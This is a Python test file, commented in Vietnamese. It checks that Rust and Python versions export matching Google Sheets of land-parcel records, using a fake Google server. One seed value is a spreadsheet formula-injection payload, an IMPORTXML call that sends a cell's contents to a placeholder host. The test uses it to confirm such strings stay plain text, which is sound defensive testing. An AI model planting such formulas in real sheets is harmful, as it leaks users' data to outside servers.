"""So bản Rust `banin-may-chu kho-drive sheet so-theo-doi | phan-loai` (rust/crates/kho_drive/src/sheet) với lượt nền của bản Python
(`so_theo_doi_sheet.chay_mot_luot`, `phan_loai_sheet.chay_mot_luot` — qua sheet_thu.py) trên cùng CSDL thử và cùng máy chủ Google giả
(google_gia.py) dựng lại cho mỗi bản; bảng sheet_nho đặt lại trước mỗi bản. So: kết quả lượt, trạng thái Drive (thuộc tính gồm dấu
banin_sha256), túi yêu cầu Drive, NỘI DUNG từng Sheet ô từng ô (giá trị, đậm, cỡ, nền, dạng số, xuống dòng, khóa khung, lọc, độ rộng cột),
bảng sheet_nho; rồi lượt thứ hai không tải lại gì. Không gọi Google thật.

Cần nhị phân: BANIN_MAY_CHU_RUST=<banin-may-chu> (hay CARGO_TARGET_DIR/release) — `cargo build -p may_chu --release`."""

import io
import json
import os
import subprocess
import sys

import openpyxl
import pytest
from sqlalchemy import text

from trung_tam import mo_hinh as M

from . import google_gia as GG
from .test_kho_drive_rust import GOC, _sha, cua, he_thong  # noqa: F401  — cua: fixture

pytestmark = pytest.mark.nhieu_ket_noi

SHEET_THU = os.path.join(os.path.dirname(__file__), 'sheet_thu.py')


def chay(ban, cua_, goc, dia, loai, url):  # noqa: F811
    env = {k: v for k, v in os.environ.items() if not k.startswith(('BANIN_LENH_', 'TRUNG_TAM_'))}
    env.update(TRUNG_TAM_DB_URL=url, TRUNG_TAM_KHO_TEP=str(goc / 'kho'), TRUNG_TAM_KHO_DRIVE_TOKEN=str(goc / 'token.json'),
               PYTHONIOENCODING='utf-8', TRUNG_TAM_PHU_RUST='0')
    if ban == 'py':
        lenh, env['GOOGLE_GIA'] = [sys.executable, '-X', 'utf8', SHEET_THU, loai], dia
    else:
        lenh, env['BANIN_GOOGLE_GOC_THU'] = [cua_, 'kho-drive', 'sheet', loai, '--in-ket-qua'], dia
    r = subprocess.run(lenh, cwd=GOC, env=env, capture_output=True, timeout=300)
    assert r.returncode == 0, (ban, r.stdout.decode('utf-8', 'replace'), r.stderr.decode('utf-8', 'replace'))
    return json.loads(r.stdout.decode('utf-8').strip().splitlines()[-1])


def _nho(phien):
    return sorted(tuple(r) for r in phien.execute(text('SELECT khoa, dia_ban_id, id_sheet, dau FROM sheet_nho')))


def hai_ban(cua_, tmp_path, url, phien, dung, loai, nho=()):
    kq = {}
    for ban in ('py', 'rs'):
        phien.execute(text('DELETE FROM sheet_nho'))
        for k, db, id_s, dau in nho:
            phien.execute(text('INSERT INTO sheet_nho (khoa, dia_ban_id, id_sheet, dau, luc) VALUES (:k, :d, :i, :x, clock_timestamp())'),
                          {'k': k, 'd': db, 'i': id_s, 'x': dau})
        phien.commit()
        goc = tmp_path / ban
        (goc / 'kho').mkdir(parents=True)
        GG.token(goc / 'token.json')
        dr = GG.Drive()
        dung(goc, dr)
        sv = GG.may_chu(dr)
        try:
            dia = f'http://127.0.0.1:{sv.server_address[1]}'
            ra = chay(ban, cua_, goc, dia, loai, url)
            moc = len(dr.nhat_ky)
            ra2 = chay(ban, cua_, goc, dia, loai, url)              # lượt hai: dấu đúng → không tải gì
        finally:
            sv.shutdown()
        lan2 = [x for x in dr.nhat_ky[moc:] if x.get('duong') != '/token']
        assert not [x for x in lan2 if x['method'] != 'GET'], (ban, lan2)
        phien.expire_all()
        kq[ban] = {'ra': dr.doi_id(ra), 'ra2': dr.doi_id(ra2), 'drive': dr.anh(), 'yeu_cau': dr.yeu_cau(), 'sheet': GG.sheet_xlsx(dr),
                   'nho': [(k, d, dr.doi_id(i), x) for k, d, i, x in _nho(phien)]}
    for k in ('ra', 'ra2', 'drive', 'yeu_cau', 'sheet', 'nho'):
        assert kq['py'][k] == kq['rs'][k], k
    return kq['rs']


# ------------------------------------------------------------------------------------------------------------------------ sổ theo dõi
def _xa(phien, ten, ma):
    db = M.Locality(ma=ma, ten_tinh='T', ten_xa=ten)
    phien.add(db)
    phien.flush()
    return db


def _so(phien, db, dong):
    for i, (ma, to, to3, gcn, don, them) in enumerate(dong):
        thua = ma.split('_')[1]
        gt = {'Mã tờ-thửa': ma, 'Số tờ bản đồ': to, 'Số thứ tự thửa đất': thua, 'Số tờ bản đồ (3 cấp)': to3, **them}
        phien.add(M.ParcelTracking(dia_ban_id=db.id, tab='THEO DÕI', ma_to_thua=ma, thu_tu=i, gia_tri=gt, da_nop_gcn=gcn, da_nop_don=don))


def _seed_so(phien):
    a = _xa(phien, 'Xã Sổ Một', 'tinh_t/xa_so1')
    phien.add_all([M.Hamlet(dia_ban_id=a.id, ten='Thôn A', thu_tu=1, to_ban_do=['1', '2'], thon_cu={'Cũ Y': ['20'], 'Cũ X': ['10']}),
                   M.Hamlet(dia_ban_id=a.id, ten='Thôn B', thu_tu=2, to_ban_do=['2', '03']),
                   M.Hamlet(dia_ban_id=a.id, ten='Thôn: C/D', thu_tu=3, to_ban_do=['4'])])
    _so(phien, a, [
        ('1_5', '1', '10', False, False, {'Thông tin chủ': 'Nguyễn Văn Á', 'Diện tích': '125.50', 'Loại đất': 'ONT'}),
        ('1_3', '1', '20', True, False, {}),
        ('2_7', '2', '10', False, False, {'Ghi chú': 'tờ chung', 'Diện tích': '047'}),
        ('2_10', '2', '', False, True, {}),
        ('3_1', '3', '', False, False, {'Lý do chưa thu': 'đi vắng', 'Thông tin chủ': '=IMPORTXML("http://x.invalid/?q="&L2,"//a")',
                                        'Ghi chú': '=1+1'}),    # chữ '=…' của sổ: ô chữ trên Sheet, không thành công thức (BM-9)
        ('9_1', '9', '', False, False, {'Diện tích': '=2'}),     # tờ không thôn nào khai → Chưa gán thôn
        ('4_2', '4', None, False, False, {'Xã 3 cấp': 'X', 'Số thứ tự thửa đất (3 cấp)': '12'}),
    ])
    b = _xa(phien, 'Xã Hai', 'tinh_t/xa_so2')
    _so(phien, b, [('1_1', '1', '', False, False, {})])
    c = _xa(phien, 'Xã Ba', 'tinh_t/xa_so3')
    phien.add(M.Hamlet(dia_ban_id=c.id, ten='=Thôn Một', thu_tu=1, to_ban_do=['5']))          # tên thôn '=…': ô chữ ở tab Tổng hợp
    _so(phien, c, [('5_1', '5', '', False, False, {'Thông tin chủ': 'Lê B'})])
    phien.commit()
    return a.id, b.id, c.id


def test_so_theo_doi_trung_python(cua, tmp_path, phien, url_thu):  # noqa: F811
    a, b, c = _seed_so(phien)

    def dung(goc, dr):
        he_thong(dr)
        dr.them('Sổ theo dõi theo thôn — Xã Sổ Một', 'my_drive', loai=GG.SHEET,
                thuoc_tinh={'banin_so_theo_doi': str(a), 'banin_sha256': 'cu'})
    kq = hai_ban(cua, tmp_path, url_thu, phien, dung, 'so-theo-doi', nho=[('banin_so_theo_doi', c, 'xoa_roi', 'cu')])
    ra = dict((x[0], x[1]) for x in kq['ra'])
    assert ra[a] == 'id:Sổ theo dõi theo thôn — Xã Sổ Một' and ra[b] is None and ra[c] == 'id:Sổ theo dõi theo thôn — Xã Ba'
    tab = kq['sheet']['Sổ theo dõi theo thôn — Xã Sổ Một']['tab']
    assert tab == ['Tổng hợp', 'Thôn A', 'Thôn B', 'Thôn_ C_D', 'Chưa gán thôn'], tab
    tong = kq['sheet']['Sổ theo dõi theo thôn — Xã Sổ Một']['Tổng hợp']['o']
    assert ['Thôn A', 4, 1, 1, 2, 0.5] in tong and ['Cả xã (mỗi thửa một lần)', 7, 1, 1, 5, 2 / 7] in tong
    assert ['Chưa gán thôn cũ', 4, 0, 1, 3, 0.25] in tong
    # chữ '=…' (chủ, ghi chú, diện tích dạng chữ, tên thôn) đọc lại nguyên văn, không ô nào là công thức — cả hai bản
    gia_tri = {v for s in kq['sheet'].values() for t in s['tab'] for d in s[t]['o'] for v in d if isinstance(v, str)}
    assert {'=IMPORTXML("http://x.invalid/?q="&L2,"//a")', '=1+1', '=2', '=Thôn Một'} <= gia_tri
    assert not [(t, s[t]['cong_thuc']) for s in kq['sheet'].values() for t in s['tab'] if s[t]['cong_thuc']]


# ------------------------------------------------------------------------------------------------------------------------ phân loại
COT = ['STT', 'Mã tờ-thửa', 'TDP', 'Số tờ bản đồ', 'Số thứ tự thửa đất', 'Thông tin chủ', 'Ghi chú', 'Tên chủ', 'Tên hồ sơ']


def _xlsx(theo_sheet):
    wb = openpyxl.Workbook()
    wb.remove(wb.active)
    for sheet, ds in theo_sheet.items():
        ws = wb.create_sheet(sheet)
        ws.append([sheet.upper()])
        ws.append(COT)
        for i, (ma, ttc, tc) in enumerate(ds, 1):
            to, thua = ma.split('_')
            ws.append([i, ma, 'TDP A', int(to), int(thua), ttc, None, tc, None])
    b = io.BytesIO()
    wb.save(b)
    return b.getvalue()


def test_phan_loai_trung_python(cua, tmp_path, phien, url_thu):  # noqa: F811
    db = _xa(phien, 'Xã Phân Loại', 'tinh_t/xa_pl')
    noi = _xlsx({'NN - Có chủ': [('1_1', 'Ông A', None), ('1_2', None, 'Bà B')], 'Đất ở': [('3_4', None, None)]})
    t = M.FileRecord(sha256=_sha(noi), co=len(noi))
    phien.add(t)
    phien.flush()
    phien.add(M.LocalityFile(dia_ban_id=db.id, duong='dot/p_a/phan_loai/PHAN_LOAI_DAT.xlsx', tep_id=t.id))
    phien.add_all([M.ParcelClassification(dia_ban_id=db.id, tdp='TDP A', phien='p_a', ma_to_thua='1_1', gia_tri={}),
                   M.ParcelClassification(dia_ban_id=db.id, tdp='TDP B', phien='p_b', ma_to_thua='5_1', gia_tri={}),
                   M.OpenedClassification(dia_ban_id=db.id, phien='p_cu', luc=text('clock_timestamp()')),
                   M.ParcelOwnerAssignment(dia_ban_id=db.id, ma_to_thua='1_1', gia_tri={'TDP': 'TDP A', 'Tên chủ': 'An', 'Thời điểm': '2026-11-01 10:00:00'}),
                   M.ParcelOwnerAssignment(dia_ban_id=db.id, ma_to_thua='1_2', gia_tri={'TDP': 'TDP B', 'Tên chủ': 'Khác TDP'}),
                   M.ParcelOwnerAssignment(dia_ban_id=db.id, ma_to_thua='8_8', gia_tri={'Sheet': 'Ngoài danh sách phân loại', 'Tên chủ': 'Ngoài'}),
                   M.OwnerAssignmentEdit(dia_ban_id=db.id, ma_to_thua='1_1', gia_tri={'Ghi chú': 'Đã gặp chủ', 'luc': {'Ghi chú': '2026-11-21 10:00:00'}}),
                   M.OwnerAssignmentEdit(dia_ban_id=db.id, ma_to_thua='3_4', gia_tri={'Thông tin chủ': 'Chủ mới', 'luc': {'Thông tin chủ': '2026-11-20 08:00'}}),
                   M.ParcelTracking(dia_ban_id=db.id, tab='THEO DÕI', ma_to_thua='1_2', thu_tu=0, da_nop_gcn=True,
                                 gia_tri={'Mã tờ-thửa': '1_2', 'Hồ sơ GCN/GT': ' AB 100001 ', 'Đơn ĐKĐĐ': 'AB 100001'})])
    phien.commit()

    def dung(goc, dr):
        he_thong(dr)
        p = goc / 'kho' / t.sha256[:2] / t.sha256[2:4] / t.sha256
        p.parent.mkdir(parents=True, exist_ok=True)
        p.write_bytes(noi)
    kq = hai_ban(cua, tmp_path, url_thu, phien, dung, 'phan-loai')
    ra = {(x[0], x[1]): x[2] for x in kq['ra']}
    assert ra == {(db.id, 'p_a'): 'id:Danh sách phân loại — Xã Phân Loại — TDP A', (db.id, 'p_b'): None, (db.id, 'p_cu'): None}, ra
    assert {x[0] for x in kq['drive'] if x[1] == GG.THU_MUC} >= {'Bá Nin — Dữ liệu/Xã Phân Loại/0. Bảng theo dõi'}
